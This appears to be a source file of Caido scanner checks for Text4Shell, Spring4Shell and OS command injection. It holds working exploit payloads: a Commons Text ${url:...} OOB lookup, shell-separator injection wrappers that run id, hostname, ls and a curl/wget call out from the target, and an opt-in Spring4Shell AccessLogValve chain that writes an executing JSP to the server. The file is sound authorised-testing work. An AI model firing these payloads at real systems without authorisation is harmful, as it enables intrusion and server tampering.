import { continueWith, defineCheck, done, Severity, type Finding } from "engine";
import type { Request, RequestSpec } from "caido:utils";

import { createOobCheck } from "../_shared/oob-check";
import { extractParameters, type Parameter } from "../../utils";
import { keyStrategy } from "../../utils/key";
import { randomHex } from "../../utils/crypto-lite";
import { Tags } from "../tags";

// ===========================================================================
// Text4Shell — CVE-2022-42889 (Apache Commons Text StringSubstitutor)
// ===========================================================================
//
// Commons Text interpolation evaluates `${...}` lookups. The `url` / `dns`
// lookups reach out to an attacker host, which a unique OOB callback confirms
// benignly — no command is run, only a lookup is forced. (The `${script:...}`
// lookup would be true RCE; we deliberately do NOT send it.)

export const text4shell = createOobCheck({
  id: "text4shell",
  name: "Text4Shell (CVE-2022-42889)",
  description: "Confirms Commons Text interpolation via a unique OOB lookup (benign; no command executed)",
  tags: [Tags.RCE, Tags.TEMPLATE, Tags.INJECTION],
  severity: Severity.CRITICAL,
  payload: (host) => `\${url:UTF-8:http://${host}/}`,
  oracle:
    "A unique callback followed a Commons Text ${url:...} interpolation, confirming the vulnerable StringSubstitutor path. Remote code execution is reachable via the ${script:...} lookup, which this check does not exercise.",
});

// ===========================================================================
// Spring4Shell — CVE-2022-22965 (Spring Core data binding -> classLoader)
// ===========================================================================
//
// Benign, non-destructive detection. The weaponized PoC writes a JSP webshell
// via `class.module.classLoader.resources...`; we never do that. Instead we
// probe the vulnerable data-binding path with an inert property: on a
// vulnerable Spring+Tomcat the malformed `class.module.classLoader.*` binding
// throws and returns HTTP 400, while a benign control property does not. The
// status differential is a candidate, not proof of code execution.

const SPRING_PROBE = "class.module.classLoader.DefaultAssertionStatus=nonsense";
const SPRING_CONTROL = "offensia.control.property.unused=nonsense";

function appendQuery(existing: string, extra: string): string {
  return existing.length > 0 ? `${existing}&${extra}` : extra;
}

export const spring4shell = defineCheck<{ done: boolean }>(({ step }) => {
  step("probe", async (state, context) => {
    const request = context.target.request;

    const baselineSpec = request.toSpec();
    const controlSpec = request.toSpec();
    controlSpec.setQuery(appendQuery(controlSpec.getQuery(), SPRING_CONTROL));
    const probeSpec = request.toSpec();
    probeSpec.setQuery(appendQuery(probeSpec.getQuery(), SPRING_PROBE));

    try {
      const baseline = await context.sdk.requests.send(baselineSpec);
      const control = await context.sdk.requests.send(controlSpec);
      const probe = await context.sdk.requests.send(probeSpec);

      const baselineCode = baseline.response?.getCode();
      const controlCode = control.response?.getCode();
      const probeCode = probe.response?.getCode();
      if (baselineCode === undefined || probeCode === undefined) return done({ state });

      // Vulnerable signal: the crafted classLoader binding rejects with 400,
      // but the baseline and a benign control property do not. A server that
      // 400s on any unknown property (control also 400) is not a signal.
      const probeRejects = probeCode === 400;
      const baselineOk = baselineCode !== 400;
      const controlOk = controlCode !== 400;

      if (probeRejects && baselineOk && controlOk) {
        const finding: Finding = {
          name: "Spring4Shell (CVE-2022-22965) data-binding candidate",
          description:
            `The crafted Spring data-binding property \`class.module.classLoader.DefaultAssertionStatus\` ` +
            `made the endpoint return **HTTP 400**, while the baseline returned ${baselineCode} and a benign ` +
            `control property returned ${controlCode ?? "n/a"}. This matches the Spring Core class-loader ` +
            `binding reachable in CVE-2022-22965 (Spring MVC/WebFlux on JDK 9+ with a vulnerable Spring, ` +
            `typically on Tomcat).\n\n` +
            `**Why candidate, not confirmed:** full confirmation requires writing a JSP webshell via ` +
            `\`class.module.classLoader.resources.context.parent.pipeline.first.*\`, which is destructive and ` +
            `**deliberately not performed** by this plugin. Validate in a lab with a benign marker file.\n\n` +
            `**Fix:** upgrade Spring Framework to 5.3.18 / 5.2.20 or later.`,
          severity: Severity.MEDIUM,
          validationStatus: "suspected",
          correlation: { requestID: probe.request.getId(), locations: [] },
        };
        return done({ findings: [finding], state });
      }
    } catch {
      // network error — ignore
    }
    return done({ state });
  });

  return {
    metadata: {
      id: "spring4shell",
      name: "Spring4Shell (CVE-2022-22965)",
      description: "Benign data-binding differential for Spring Core class-loader injection (no webshell written)",
      type: "active",
      tags: [Tags.RCE, Tags.FRAMEWORK, Tags.INJECTION],
      severities: [Severity.MEDIUM],
      aggressivity: { minRequests: 2, maxRequests: 3 },
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ done: false }),
    when: () => true,
  };
});

// ===========================================================================
// Benign RCE recon — read-only host reconnaissance over a confirmed injection
// ===========================================================================
//
// When an OS command-injection point echoes output in-band, run a fixed set of
// READ-ONLY reconnaissance commands and capture the result between unique
// markers. Strictly non-destructive: identity, hostname, internal/external IP,
// working directory and a directory listing. No writes, no deletes, no shells
// opened. This is the "benign RCE" the operator asked for: prove execution by
// showing the remote host, nothing more.

type ReconState = {
  targets: Parameter[];
  targetIndex: number;
  wrapperIndex: number;
  startMarker: string;
  endMarker: string;
};

// Read-only recon. External IP is best-effort via a short-timeout request the
// target makes to a public echo service; it is skipped silently if unavailable.
function reconCommand(start: string, end: string): string {
  return [
    `echo ${start}`,
    `id`,
    `echo HOST=$(hostname 2>/dev/null)`,
    `echo INT_IP=$(hostname -I 2>/dev/null || hostname -i 2>/dev/null)`,
    `echo EXT_IP=$(curl -s --max-time 3 https://api.ipify.org 2>/dev/null || wget -qO- --timeout=3 https://api.ipify.org 2>/dev/null)`,
    `echo CWD=$(pwd 2>/dev/null)`,
    `echo DIRS=$(ls -a 2>/dev/null | head -30 | tr '\\n' ',')`,
    `echo ${end}`,
  ].join("; ");
}

const WRAPPERS: Array<(original: string, cmd: string) => string> = [
  (o, c) => `${o}; ${c}`,
  (o, c) => `${o} | ${c}`,
  (o, c) => `${o}\n${c}`,
  (o, c) => `${o} && ${c}`,
  (o, c) => `${o}$(${c})`,
  (o, c) => `${o}' ; ${c} ; '`,
  (o, c) => `${o}" ; ${c} ; "`,
];

function extractRecon(body: string, start: string, end: string): string | undefined {
  const startIdx = body.indexOf(start);
  if (startIdx === -1) return undefined;
  const endIdx = body.indexOf(end, startIdx + start.length);
  if (endIdx === -1) return undefined;
  return body.slice(startIdx + start.length, endIdx).trim();
}

export const rceRecon = defineCheck<ReconState>(({ step }) => {
  step("build", (state, context) => {
    const targets = extractParameters(context);
    if (targets.length === 0) return done({ state });
    const nonce = randomHex(4);
    return continueWith({
      nextStep: "probe",
      state: {
        ...state,
        targets,
        targetIndex: 0,
        wrapperIndex: 0,
        startMarker: `o4xR${nonce}START`,
        endMarker: `o4xR${nonce}END`,
      },
    });
  });

  step("probe", async (state, context) => {
    if (state.targetIndex >= state.targets.length) return done({ state });
    const param = state.targets[state.targetIndex];
    if (param === undefined) return done({ state });

    if (state.wrapperIndex >= WRAPPERS.length) {
      return continueWith({
        nextStep: "probe",
        state: { ...state, targetIndex: state.targetIndex + 1, wrapperIndex: 0 },
      });
    }

    const wrapper = WRAPPERS[state.wrapperIndex]!;
    const cmd = reconCommand(state.startMarker, state.endMarker);
    const injected = wrapper(param.value, cmd);

    try {
      const { request, response } = await context.sdk.requests.send(param.inject(injected));
      const body = response?.getBody()?.toText() ?? "";
      const recon = extractRecon(body, state.startMarker, state.endMarker);
      if (recon !== undefined) {
        const finding: Finding = {
          name: `OS Command Injection (benign RCE recon) in parameter '${param.name}'`,
          description:
            `Read-only commands executed on the remote host via parameter \`${param.name}\` and their output ` +
            `was returned in-band. Only reconnaissance commands were run (identity, hostname, internal/external ` +
            `IP, working directory, directory listing) — no writes, deletes or interactive shell.\n\n` +
            `**Recovered host context:**\n\`\`\`\n${recon.slice(0, 2000)}\n\`\`\`\n\n` +
            `**Impact:** confirmed remote code execution. **Fix:** never pass user input to a shell; use ` +
            `parameterised process APIs with an allow-list.`,
          severity: Severity.CRITICAL,
          validationStatus: "exploitable",
          correlation: { requestID: request.getId(), locations: [] },
        };
        return done({ findings: [finding], state });
      }
    } catch {
      // network error — continue
    }

    return continueWith({
      nextStep: "probe",
      state: { ...state, wrapperIndex: state.wrapperIndex + 1 },
    });
  });

  return {
    metadata: {
      id: "rce-recon",
      name: "OS Command Injection — benign host recon",
      description:
        "On an in-band command-injection point, runs read-only recon (hostname, internal/external IP, directories) to prove execution. No writes.",
      type: "active",
      tags: [Tags.COMMAND_EXECUTION, Tags.RCE, Tags.RECON],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 1, maxRequests: "Infinity" },
    },
    dedupeKey: keyStrategy().withMethod().withHost().withPort().withPath().build(),
    initState: () => ({ targets: [], targetIndex: 0, wrapperIndex: 0, startMarker: "", endMarker: "" }),
    when: () => true,
  };
});

// ===========================================================================
// Spring4Shell passive watch — observe the data-binding path (no requests)
// ===========================================================================
//
// Ported from the v2.0.x line. Passively flags requests whose parameter names
// reach `class.module.classLoader` (the CVE-2022-22965 data-binding sink),
// highlighting the Tomcat AccessLogValve property chain when present. No
// parameter VALUES are ever copied into the finding, and no request is sent —
// it is a candidate signal for manual review, not proof of vulnerability.

type Spring4ShellField = { source: string; valve: boolean };

const SPRING4SHELL_VALVE_PROPS =
  /^class\.module\.classloader\.resources\.context\.parent\.pipeline\.first\.(?:pattern|suffix|directory|prefix|filedateformat)$/;

function spring4ShellObservedFields(request: Request): Spring4ShellField[] {
  const fields: Spring4ShellField[] = [];
  const add = (name: string, source: string): void => {
    let normalized = String(name).toLowerCase();
    try {
      normalized = decodeURIComponent(normalized);
    } catch {
      /* keep the already-decoded form */
    }
    if (/^class\.module\.classloader(?:\.|$)/.test(normalized)) {
      fields.push({ source, valve: SPRING4SHELL_VALVE_PROPS.test(normalized) });
    }
  };
  for (const name of new URLSearchParams((request.getQuery() ?? "").replace(/^\?/, "")).keys()) {
    add(name, "query");
  }
  const contentType = (request.getHeader("content-type") ?? []).join(";").toLowerCase();
  const body = (request.getBody()?.toText() ?? "").slice(0, 65536);
  if (contentType.includes("application/x-www-form-urlencoded")) {
    for (const name of new URLSearchParams(body).keys()) add(name, "form body");
  } else if (contentType.includes("multipart/form-data")) {
    for (const match of body.matchAll(/\bname="([^"]{1,512})"/gi)) add(match[1]!, "multipart form");
  }
  return fields;
}

export const spring4shellPassive = defineCheck<Record<string, never>>(({ step }) => {
  step("inspect", (state, context) => {
    const fields = spring4ShellObservedFields(context.target.request);
    if (fields.length === 0) return done({ state });
    const valve = fields.some((field) => field.valve);
    const sources = [...new Set(fields.map((field) => field.source))].join(" and ");
    const finding: Finding = {
      name: valve
        ? "Spring4Shell AccessLogValve exploit path observed"
        : "Spring4Shell classloader binding path observed",
      description:
        `CVE-2022-22965 candidate: a ${sources} parameter reaches \`class.module.classLoader\`` +
        `${valve ? " and the Tomcat AccessLogValve property chain" : ""}. This is an observed request ` +
        `pattern, not proof that the endpoint binds the field or that the server is vulnerable. The reported ` +
        `exploit also requires a vulnerable Spring version, JDK 9+ and a compatible WAR/container deployment. ` +
        `Use the separately selected JSP proof check only with authorization for a server-side file write. ` +
        `No parameter values are copied into this finding.`,
      severity: Severity.INFO,
      validationStatus: "suspected",
      correlation: { requestID: context.target.request.getId(), locations: [] },
    };
    return done({ findings: [finding], state });
  });

  return {
    metadata: {
      id: "spring4shell-passive",
      name: "Spring4Shell Passive Watch",
      description:
        "Observes CVE-2022-22965 data-binding parameter paths in query and form traffic; candidate only, no requests sent",
      type: "passive",
      tags: [Tags.FRAMEWORK, Tags.RCE, Tags.INFORMATION_DISCLOSURE],
      severities: [Severity.INFO],
      aggressivity: { minRequests: 0, maxRequests: 0 },
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true,
  };
});

// ===========================================================================
// Spring4Shell JSP proof — explicit opt-in, writes a MARKER-ONLY JSP
// ===========================================================================
//
// Ported from the v2.0.x line. This is the one active check that writes to the
// target, so it is gated behind `config.allowSpring4ShellWriteProbe === true`
// (set only via the per-scan JSP write opt-in; apiStartActiveScan rejects
// selecting the check without it). The written JSP prints a unique marker and
// attempts to self-delete — it accepts NO commands (no Runtime.exec, no cmd
// parameter), so it proves the file-write/JSP-execution path without planting
// a usable webshell. Best-effort restore of common Tomcat access-log settings
// runs in a finally block.

const SPRING4SHELL_VALVE = "class.module.classLoader.resources.context.parent.pipeline.first.";

export function spring4ShellFormSpec(request: Request, fields: Record<string, string>): RequestSpec {
  const spec = request.toSpec();
  const encoded = new URLSearchParams(
    Object.entries(fields).map(([name, value]): [string, string] => [SPRING4SHELL_VALVE + name, value]),
  ).toString();
  if (/^(?:GET|HEAD)$/i.test(request.getMethod() ?? "")) {
    spec.setMethod("GET");
    const original = (request.getQuery() ?? "").replace(/^\?/, "");
    spec.setQuery(original ? `${original}&${encoded}` : encoded);
    spec.setBody("");
    return spec;
  }
  spec.setMethod("POST");
  spec.setHeader("Content-Type", "application/x-www-form-urlencoded");
  spec.setBody(encoded);
  return spec;
}

const spring4ShellDelay = (ms: number): Promise<void> => new Promise((resolve) => setTimeout(resolve, ms));

export const spring4shellJspProof = defineCheck<Record<string, never>>(({ step }) => {
  step("prove", async (state, context) => {
    if (context.config?.allowSpring4ShellWriteProbe !== true) return done({ state });
    const source = context.target.request;
    const nonce = randomHex(8);
    const filename = `offensia-s4s-${nonce}.jsp`;
    const marker = `OFFENSIA_S4S_PROOF:${nonce}`;
    const jspPath = `/${filename}`;
    const getSpec = (path: string): RequestSpec => {
      const spec = source.toSpec();
      spec.setMethod("GET");
      spec.setPath(path);
      spec.setQuery("");
      spec.setBody("");
      return spec;
    };

    // Never overwrite an existing resource, including a soft-404 returning 200.
    const preflight = await context.sdk.requests.send(getSpec(jspPath));
    if (preflight.response?.getCode() !== 404) return done({ state });

    let changed = false;
    try {
      const pattern =
        `%{X-OffensIA-S4S-Open}i out.print("${marker}"); ` +
        `new java.io.File(application.getRealPath(request.getServletPath())).delete(); %{X-OffensIA-S4S-Close}i`;
      changed = true;
      const setup = spring4ShellFormSpec(source, {
        pattern,
        suffix: ".jsp",
        directory: "webapps/ROOT",
        prefix: filename.slice(0, -4),
        fileDateFormat: "",
      });
      setup.setHeader("X-OffensIA-S4S-Open", "<%");
      setup.setHeader("X-OffensIA-S4S-Close", "%>//");
      await context.sdk.requests.send(setup);
      // Tomcat re-checks access-log rotation at most once per second; wait for
      // the changed fileDateFormat to reopen the log at the JSP destination.
      await spring4ShellDelay(1200);
      const trigger = getSpec(source.getPath());
      trigger.setHeader("X-OffensIA-S4S-Open", "<%");
      trigger.setHeader("X-OffensIA-S4S-Close", "%>//");
      await context.sdk.requests.send(trigger);
    } finally {
      if (changed) {
        // The remote original values cannot be read through this vulnerability;
        // restore Tomcat's usual access-log settings on a best-effort basis.
        await context.sdk.requests.send(
          spring4ShellFormSpec(source, {
            pattern: "common",
            suffix: ".txt",
            directory: "logs",
            prefix: "localhost_access_log",
            fileDateFormat: ".yyyy-MM-dd",
          }),
        );
      }
    }

    for (let attempt = 0; attempt < 5; attempt++) {
      if (attempt) await spring4ShellDelay(1000);
      const verified = await context.sdk.requests.send(getSpec(jspPath));
      const text = verified.response?.getBody()?.toText() ?? "";
      if (verified.response?.getCode() === 200 && text.includes(marker)) {
        const finding: Finding = {
          name: "Spring4Shell (CVE-2022-22965) JSP execution confirmed",
          description:
            `A unique marker was written through the Tomcat AccessLogValve and returned by \`${jspPath}\` as an ` +
            `executed JSP. The JSP contains only a fixed marker print and a self-delete attempt; it accepts no ` +
            `commands. This proves the reported server-side file-write and JSP execution path. The check tried to ` +
            `restore common Tomcat access-log settings but cannot recover a custom original configuration — verify ` +
            `the log configuration and remove \`${jspPath}\` manually if it remains.`,
          // The monorepo validation vocabulary has no "confirmed"; "exploitable"
          // is its strongest status for proven code execution.
          severity: Severity.CRITICAL,
          validationStatus: "exploitable",
          correlation: { requestID: verified.request.getId(), locations: [] },
        };
        return done({ findings: [finding], state });
      }
    }
    return done({ state });
  });

  return {
    metadata: {
      id: "spring4shell-jsp-proof",
      name: "Spring4Shell JSP Proof (writes server file)",
      description:
        "Explicit opt-in only: changes Tomcat access-log settings, writes a marker-only JSP, checks execution, then attempts restore and self-delete",
      type: "active",
      tags: [Tags.FRAMEWORK, Tags.RCE],
      severities: [Severity.CRITICAL],
      aggressivity: { minRequests: 5, maxRequests: 6 },
    },
    dedupeKey: keyStrategy().withHost().withPort().withPath().build(),
    initState: () => ({}),
    when: () => true,
  };
});
